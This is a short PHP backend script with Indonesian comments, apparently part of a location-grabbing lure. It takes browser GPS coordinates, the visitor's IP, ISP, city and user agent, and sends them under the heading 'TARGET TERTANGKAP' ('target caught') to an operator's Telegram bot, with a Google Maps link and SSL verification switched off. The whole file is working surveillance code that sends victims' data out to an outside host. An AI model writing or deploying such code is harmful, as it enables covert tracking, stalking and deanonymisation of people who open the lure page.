<?php
// send.php — Versi Perbaikan
header('Content-Type: application/json');
header('Access-Control-Allow-Origin: *');

// Ambil konfigurasi
require_once 'config.php';

// Tangkap data dari JavaScript
$json = file_get_contents('php://input');
$data = json_decode($json, true);

// Jika data kosong, kirim peringatan ke telegram (opsional, untuk debug)
if (!$data) {
    $data = ['latitude' => 'Gagal', 'longitude' => 'Gagal', 'accuracy' => '0'];
}

$lat = $data['latitude'] ?? 'Unknown';
$lon = $data['longitude'] ?? 'Unknown';
$acc = $data['accuracy'] ?? 'Unknown';
$ip = $_SERVER['REMOTE_ADDR'] ?? 'Unknown';
$ua = $_SERVER['HTTP_USER_AGENT'] ?? 'Unknown';
$waktu = date('Y-m-d H:i:s');

// Ambil Info ISP (Gunakan fungsi yang lebih aman)
$isp_info = @file_get_contents("http://ip-api.com/json/{$ip}?fields=status,country,regionName,city,isp,org,query");
$isp = json_decode($isp_info, true);

$maps = ($lat !== 'Unknown') ? "https://www.google.com/maps?q={$lat},{$lon}" : "Tidak ada GPS";

// Susun Pesan
$msg = "📍 *TARGET TERTANGKAP*\n\n";
$msg .= "⏰ Waktu: {$waktu}\n";
$msg .= "🌐 IP: `{$ip}`\n";
$msg .= "📡 ISP: " . ($isp['isp'] ?? 'Unknown') . "\n";
$msg .= "🏙️ Kota: " . ($isp['city'] ?? 'Unknown') . ", " . ($isp['regionName'] ?? 'Unknown') . "\n";
$msg .= "🎯 GPS: {$lat}, {$lon} (Akurasi: {$acc}m)\n";
$msg .= "📱 HP: " . substr($ua, 0, 50) . "...\n\n";
$msg .= "🔗 [Buka Google Maps]({$maps})";

// Kirim ke Telegram via cURL
$url = "https://api.telegram.org/bot" . BOT_TOKEN . "/sendMessage";
$post = [
    'chat_id' => CHAT_ID,
    'text' => $msg,
    'parse_mode' => 'Markdown'
];

$ch = curl_init($url);
curl_setopt($ch, CURLOPT_POST, 1);
curl_setopt($ch, CURLOPT_POSTFIELDS, http_build_query($post));
curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false); // Bypass SSL jika hosting error
curl_setopt($ch, CURLOPT_TIMEOUT, 10);
$res = curl_exec($ch);
curl_close($ch);

// Log hasil untuk debug
file_put_contents('log_akses.txt', "Data diterima. Respon Telegram: " . $res . "\n", FILE_APPEND);

echo json_encode(['status' => 'success']);
?>
